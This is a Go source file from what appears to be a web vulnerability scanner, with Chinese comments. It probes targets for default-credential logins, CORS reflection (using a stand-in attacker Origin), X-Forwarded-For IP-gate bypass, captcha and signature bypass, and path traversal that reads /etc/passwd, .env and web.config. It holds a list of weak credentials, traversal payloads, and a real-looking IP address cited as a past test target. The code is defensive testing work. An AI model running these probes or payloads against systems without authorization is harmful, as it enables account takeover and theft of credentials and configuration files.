package scanner

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
)

// 访问控制/认证 weakness 扩展规则（高价值，参考云端真实发现）。
// 只挑高危/有实际危害的中危；低危与无危害中危（纯版本 banner、无凭据 CORS 等）不做。
// 全部只读或仅登录验证，不做破坏性操作。

const (
	LogicDefaultCred   = "default_credential"    // 默认/弱口令登录接管（critical）
	LogicCORS          = "cors_misconfiguration" // CORS 反射任意 Origin 且允许凭据（high）
	LogicXFFBypass     = "xff_access_bypass"     // X-Forwarded-For 伪造绕过 IP 门禁（high）
	LogicFileRead      = "arbitrary_file_read"   // 路径穿越未授权读敏感文件（high）
	LogicCaptchaBypass = "captcha_bypass"        // 验证码空值/缺字段绕过（中高危，致爆破）
	LogicSignBypass    = "sign_bypass"           // 签名校验绕过（high）
)

// ---- 默认/弱口令登录接管 ----
// 覆盖国产系统常见默认凭据：RuoYi、Nacos、Druid、Weblogic、Tomcat、Jenkins、Spring Boot、MySQL、Redis 等
var logicDefaultCreds = []struct{ user, pass string }{
	// 通用 admin
	{"admin", "admin123"}, {"admin", "admin"}, {"admin", "123456"},
	{"admin", "admin888"}, {"admin", "password"}, {"admin", "12345678"},
	{"admin", "111111"}, {"admin", "000000"}, {"admin", "admin666"},
	{"admin", "admin@123"}, {"admin", "admin@2024"}, {"admin", "Admin@123"},
	{"admin", "admin123!@#"}, {"admin", "123123"}, {"admin", "666666"},
	{"admin", "888888"}, {"admin", "999999"}, {"admin", "admin2024"},
	{"admin", "P@ssw0rd"}, {"admin", "Aa123456"},
	// root
	{"root", "root"}, {"root", "123456"}, {"root", "admin"}, {"root", "password"},
	{"root", "toor"}, {"root", "root123"},
	// RuoYi（若依）
	{"admin", "admin123"}, {"ry", "admin123"}, {"ry", "ry123456"},
	// Nacos
	{"nacos", "nacos"},
	// Druid 监控台
	{"druid", "druid"}, {"admin", "druid"},
	// Tomcat
	{"tomcat", "tomcat"}, {"manager", "manager"}, {"admin", "tomcat"},
	// Jenkins
	{"admin", "admin123"}, {"admin", "password"},
	// Weblogic
	{"weblogic", "weblogic"}, {"weblogic", "welcome1"}, {"weblogic", "weblogic123"},
	// Spring Boot Admin
	{"admin", "admin123"},
	// guest/test
	{"test", "test"}, {"guest", "guest"}, {"system", "system"},
	{"user", "user"}, {"demo", "demo"},
	// 数据库弱口令
	{"mysql", "mysql"}, {"redis", "redis"}, {"postgres", "postgres"},
	{"sa", "sa"}, {"sa", "123456"}, {"sa", ""},
	{"admin", "mysql"}, {"admin", "sql"},
}

// ProbeDefaultCred 对登录端点尝试少量默认口令，成功登录即判 critical（接管）。
// 只做登录验证取会话，不做任何破坏操作；命中即停。
func ProbeDefaultCred(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) {
		return LogicFinding{}, false
	}
	if regexp.MustCompile(`(?i)(logout|captcha|verify-code|send-code|register)`).MatchString(loginURL) {
		return LogicFinding{}, false
	}
	control, controlLooksSuccess := loginNegativeControl(ctx, client, loginURL, opts)
	if controlLooksSuccess {
		return LogicFinding{}, false // catch-all 网关：任意凭据都被判登录成功
	}
	for _, c := range logicDefaultCreds {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		body := "username=" + url.QueryEscape(c.user) + "&password=" + url.QueryEscape(c.pass)
		req := DeepRequest{Method: "POST", URL: loginURL, Body: body, BodyType: "form", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		// 只有非空令牌、明确成功语义或跳转到非登录/错误页且建立会话才算接管。
		// Set-Cookie 在失败登录中也很常见，不能单独作为成功证据。
		if !loginProofIsReal(resp, control) {
			continue
		}
		return LogicFinding{
			Kind: LogicDefaultCred, URL: loginURL, Method: "POST",
			Title:    "默认/弱口令登录接管",
			Detail:   fmt.Sprintf("默认凭据 %s/%s 成功登录并取得会话，管理后台可被完全接管。", c.user, c.pass),
			Severity: "critical", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- CORS 配置错误（仅带凭据才算高危）----
// ProbeCORS 发送恶意 Origin；必须用已有会话实际读到受保护数据才确认。
func ProbeCORS(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	cookie := ep.Cookie
	if cookie == "" {
		cookie = opts.HighPrivCookie
	}
	token := ep.AuthToken
	if token == "" {
		token = opts.HighPrivToken
	}
	// 无会话时无法证明跨域读取认证数据，不报高危。
	if cookie == "" && token == "" {
		return LogicFinding{}, false
	}
	req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout,
		Headers: map[string]string{"Origin": "https://evil-attacker.example"}}
	applyLogicAuth(&req, cookie, token)
	resp := client.Do(ctx, req)
	acao := resp.Headers.Get("Access-Control-Allow-Origin")
	acac := strings.ToLower(resp.Headers.Get("Access-Control-Allow-Credentials"))
	// 反射任意 Origin（回显恶意域或 *）且允许凭据
	reflects := acao == "https://evil-attacker.example" || acao == "*"
	if !reflects || acac != "true" {
		return LogicFinding{}, false
	}
	// * + credentials 浏览器实际不允许，但回显恶意域 + credentials 是真高危
	if acao == "*" {
		return LogicFinding{}, false
	}
	// 必须在带会话时实际读取到受保护数据；401/公开页面/静态资源均不算。
	if !looksLikeProtectedData(resp) {
		return LogicFinding{}, false
	}
	return LogicFinding{
		Kind: LogicCORS, URL: ep.URL, Method: "GET",
		Title:    "CORS 配置错误（允许跨域携带凭据）",
		Detail:   "接口反射任意 Origin 且 Access-Control-Allow-Credentials: true，恶意站点可跨域读取已认证用户的敏感响应。",
		Severity: "high", StatusCode: resp.StatusCode,
		Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
	}, true
}

// ---- X-Forwarded-For 伪造绕过 IP 门禁 ----
// ProbeXFFBypass 对 403 端点伪造内网 XFF，若变 200 且有数据 → 绕过（high）。
func ProbeXFFBypass(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	if base.StatusCode != http.StatusForbidden && base.StatusCode != http.StatusUnauthorized {
		return LogicFinding{}, false
	}
	for _, xff := range []string{"127.0.0.1", "10.0.0.1", "192.168.1.1"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout,
			Headers: map[string]string{"X-Forwarded-For": xff, "X-Real-IP": xff}}
		resp := client.Do(ctx, req)
		if resp.StatusCode == http.StatusOK && looksLikeData(resp) {
			return LogicFinding{
				Kind: LogicXFFBypass, URL: ep.URL, Method: "GET",
				Title:    "X-Forwarded-For 伪造绕过访问控制",
				Detail:   fmt.Sprintf("原请求 %d 被拒，伪造 X-Forwarded-For: %s 后返回 200 并泄露数据，IP 门禁仅信任请求头可被绕过。", base.StatusCode, xff),
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
				BaselineResponse: formatLogicResponse(base),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 路径穿越未授权读敏感文件 ----
var logicTraversalTargets = []struct {
	payload string
	sig     *regexp.Regexp
	desc    string
}{
	{"../../../../etc/passwd", regexp.MustCompile(`root:.*:0:0:`), "读取 /etc/passwd"},
	{"....//....//....//etc/passwd", regexp.MustCompile(`root:.*:0:0:`), "读取 /etc/passwd（变形）"},
	{"../../../../windows/win.ini", regexp.MustCompile(`(?i)\[fonts\]|\[extensions\]`), "读取 win.ini"},
	{"../../../appsettings.json", regexp.MustCompile(`(?i)(ConnectionStrings|Password|Jwt|Secret)`), "读取 appsettings.json（含凭据）"},
	{"../../../web.config", regexp.MustCompile(`(?i)<connectionStrings|<appSettings|password=`), "读取 web.config（含凭据）"},
	{"../../../.env", regexp.MustCompile(`(?i)(DB_|SECRET|PASSWORD|API_KEY)=`), "读取 .env（含凭据）"},
}

// ProbeFileRead 对文件下载/读取类端点尝试路径穿越读敏感文件（只读）。
func ProbeFileRead(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	if !regexp.MustCompile(`(?i)(download|file|read|getfile|attach|view|open|path|filename|fid|doc)`).MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	// 找可注入的参数（query 或 path）
	q := u.Query()
	paramKey := ""
	for k := range q {
		if regexp.MustCompile(`(?i)(file|path|name|fid|doc|url|page|template|id)`).MatchString(k) {
			paramKey = k
			break
		}
	}
	for _, t := range logicTraversalTargets {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		var testURL string
		if paramKey != "" {
			nq := url.Values{}
			for k, v := range q {
				nq[k] = v
			}
			nq.Set(paramKey, t.payload)
			nu := *u
			nu.RawQuery = nq.Encode()
			testURL = nu.String()
		} else {
			// 路径末段替换
			testURL = strings.TrimRight(ep.URL, "/") + "/" + t.payload
		}
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: testURL, Timeout: opts.Timeout})
		if resp.StatusCode == 200 && t.sig.MatchString(resp.Body) {
			return LogicFinding{
				Kind: LogicFileRead, URL: testURL, Method: "GET",
				Title:    "路径穿越未授权任意文件读取",
				Detail:   "文件读取接口未校验路径，穿越" + t.desc + "，可窃取配置/凭据/源码。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: testURL}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 验证码绕过（空值/缺字段）----
// ProbeCaptchaBypass 登录提交不带验证码字段，若被接受（无验证码错误）→ 绕过，致无限爆破。
func ProbeCaptchaBypass(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) {
		return LogicFinding{}, false
	}
	// 先确认正常登录确实在验验证码：带错误验证码提交必须返回明确的验证码错误。
	// 旧逻辑只看响应里有没有 captcha/yzm 字样，静态登录页 JS 里的变量名就能通过，
	// 47.118.38.249/myweb/login.html（Element UI 静态页，POST 直接回显原页面）因此误报。
	withCaptcha := client.Do(ctx, DeepRequest{Method: "POST", URL: loginURL,
		Body: "username=admin&password=wrongpass&captcha=0000&checkCode=0000&verifycode=0000", BodyType: "form", Timeout: opts.Timeout})
	wcBody := decodeUnicode(withCaptcha.Body)
	captchaErrRe := regexp.MustCompile(`(?i)(验证码错误|验证码无效|验证码不能为空|验证码不正确|验证码已过期|验证码不匹配|请输入验证码|captcha (error|invalid|required|incorrect)|invalid captcha|incorrect captcha)`)
	if !captchaErrRe.MatchString(wcBody) {
		return LogicFinding{}, false // 没有证据证明站点在验验证码，不算绕过
	}
	// 静态页/表单页对 POST 直接回显页面本身，两次响应完全一致说明请求没被处理。
	noCaptcha := client.Do(ctx, DeepRequest{Method: "POST", URL: loginURL,
		Body: "username=admin&password=wrongpass", BodyType: "form", Timeout: opts.Timeout})
	ncBody := decodeUnicode(noCaptcha.Body)
	if wcBody == ncBody || (withCaptcha.StatusCode == noCaptcha.StatusCode && withCaptcha.Body == noCaptcha.Body) {
		return LogicFinding{}, false
	}
	// 若不再报验证码错误（转为密码错误/账号不存在），说明验证码被绕过
	captchaErr := regexp.MustCompile(`(?i)(验证码错误|验证码无效|验证码不能为空|captcha (error|invalid|required)|请输入验证码|checkcode)`).MatchString(ncBody)
	passedThrough := rePassWrong.MatchString(ncBody) || reUserNotExist.MatchString(ncBody) ||
		regexp.MustCompile(`(?i)(密码错误|密码不正确|账号不存在|用户名或密码)`).MatchString(ncBody)
	if captchaErr || !passedThrough {
		return LogicFinding{}, false
	}
	return LogicFinding{
		Kind: LogicCaptchaBypass, URL: loginURL, Method: "POST",
		Title:    "验证码绕过（缺字段跳过校验）",
		Detail:   "登录提交不携带验证码字段即跳过验证码校验（转为口令校验），可无限次自动化爆破口令。",
		Severity: "medium", StatusCode: noCaptcha.StatusCode,
		Request:  formatLogicRequest(DeepRequest{Method: "POST", URL: loginURL, Body: "username=admin&password=wrongpass"}),
		Response: formatLogicResponse(noCaptcha),
	}, true
}

// ---- 签名校验绕过 ----
// ProbeSignBypass 对带 sign 参数的接口提交空/伪造 sign，若被接受 → 绕过（high）。
func ProbeSignBypass(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	q := u.Query()
	hasSignParam := q.Get("sign") != "" || q.Get("signature") != ""
	// 基线需提及签名（签名错误/缺 sign）才说明有验签；URL 未带 sign 参数但基线报缺签同样可测。
	if !regexp.MustCompile(`(?i)(sign|签名|验签)`).MatchString(decodeUnicode(base.Body)) {
		return LogicFinding{}, false
	}
	if !hasSignParam && !regexp.MustCompile(`(?i)(missing sign|缺少.{0,4}sign|sign.{0,6}(required|missing|empty)|签名不能为空|缺少签名)`).MatchString(decodeUnicode(base.Body)) {
		return LogicFinding{}, false
	}
	key := "sign"
	if q.Get("signature") != "" {
		key = "signature"
	}
	for _, forged := range []string{"", "0", "test"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		nq := url.Values{}
		for k, v := range q {
			nq[k] = v
		}
		nq.Set(key, forged)
		nu := *u
		nu.RawQuery = nq.Encode()
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: nu.String(), Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		signErr := regexp.MustCompile(`(?i)(签名错误|签名无效|验签失败|sign (error|invalid|fail)|invalid sign)`).MatchString(rb)
		if !signErr && resp.StatusCode == 200 && (looksLikeData(resp) || regexp.MustCompile(`(?i)("code"\s*:\s*(0|200)|"success"\s*:\s*true)`).MatchString(rb)) {
			return LogicFinding{
				Kind: LogicSignBypass, URL: nu.String(), Method: "GET",
				Title:    "签名校验绕过",
				Detail:   fmt.Sprintf("接口验签可被绕过：提交 %s=%q 即通过校验并触达业务，签名形同虚设。", key, forged),
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: nu.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 会话获取（供 IDOR / 垂直越权接线）----
// 只做登录取会话，绝不执行任何破坏性操作。拿到的高权会话附到端点上测水平越权，
// 低权会话作为 LowPrivCookie 测垂直越权。拿不到会话时这两类自然不触发（不误报）。

// cookiesFromResp 从 Set-Cookie 响应头提取 name=value cookie 串（去掉 path/expire 等属性）。
func cookiesFromResp(resp DeepResponse) string {
	var parts []string
	for _, sc := range resp.Headers.Values("Set-Cookie") {
		kv := strings.TrimSpace(strings.SplitN(sc, ";", 2)[0])
		if strings.Contains(kv, "=") {
			parts = append(parts, kv)
		}
	}
	return strings.Join(parts, "; ")
}

var logicLoginFailBody = regexp.MustCompile(`(?i)(密码错误|密码不正确|用户名或密码|凭据无效|登录失败|password.*(wrong|incorrect|invalid)|invalid credentials|missing password)`)

// logicLoginCandidatesForSession 汇总登录候选：已发现的认证端点 + 常见登录路径。
func logicLoginCandidatesForSession(origin string, loginURLs []string) []string {
	seen := map[string]bool{}
	out := []string{}
	add := func(u string) {
		u = strings.TrimSpace(u)
		if u == "" || seen[u] {
			return
		}
		if regexp.MustCompile(`(?i)(logout|captcha|verify-code|send-code|register|signup)`).MatchString(u) {
			return
		}
		seen[u] = true
		out = append(out, u)
	}
	for _, u := range loginURLs {
		if logicAuthPath.MatchString(u) {
			add(u)
		}
	}
	for _, p := range []string{"/login", "/admin/login", "/api/auth/login", "/login.php", "/user/login", "/api/login", "/admin/loginvalidate.php", "/signin"} {
		add(origin + p)
	}
	return out
}

// AcquireLogicSessions 尝试取得高权与低权会话 cookie。
// 高权：任意用户登录（无凭据即签发会话）或默认口令登录。
// 低权：/lowpriv 之类低权会话端点，或任意登录的普通用户（id=2）。
func AcquireLogicSessions(ctx context.Context, client *DeepClient, origin string, loginURLs []string, opts LogicOptions) (high, low string) {
	cands := logicLoginCandidatesForSession(origin, loginURLs)
	// 1) 任意用户登录：无凭据 GET（含 ?id=1）即下发会话。
	for _, u := range cands {
		if ctx.Err() != nil || high != "" {
			break
		}
		for _, variant := range []string{u, u + "?id=1"} {
			resp := client.Do(ctx, DeepRequest{Method: "GET", URL: variant, Timeout: opts.Timeout})
			ck := cookiesFromResp(resp)
			if resp.StatusCode == http.StatusOK && ck != "" && !logicLoginFailBody.MatchString(decodeUnicode(resp.Body)) {
				high = ck
				break
			}
		}
	}
	// 2) 默认口令登录取高权会话（先过负对照，避免把 catch-all 的 302 当成会话）。
	if high == "" {
		for _, u := range cands {
			control, controlOK := loginNegativeControl(ctx, client, u, opts)
			if controlOK {
				continue
			}
			if ctx.Err() != nil || high != "" {
				break
			}
			for _, c := range logicDefaultCreds {
				body := "username=" + url.QueryEscape(c.user) + "&password=" + url.QueryEscape(c.pass)
				resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "form", Timeout: opts.Timeout})
				ck := cookiesFromResp(resp)
				success := loginProofIsReal(resp, control)
				if success && ck != "" {
					high = ck
					break
				}
			}
		}
	}
	// 3) 低权会话：专用低权端点，或任意登录普通用户。
	lowResp := client.Do(ctx, DeepRequest{Method: "GET", URL: origin + "/lowpriv", Timeout: opts.Timeout})
	if ck := cookiesFromResp(lowResp); ck != "" && lowResp.StatusCode == http.StatusOK {
		low = ck
	}
	if low == "" {
		for _, u := range cands {
			if ctx.Err() != nil {
				break
			}
			resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u + "?id=2", Timeout: opts.Timeout})
			if ck := cookiesFromResp(resp); ck != "" && resp.StatusCode == http.StatusOK && !logicLoginFailBody.MatchString(decodeUnicode(resp.Body)) {
				low = ck
				break
			}
		}
	}
	return high, low
}
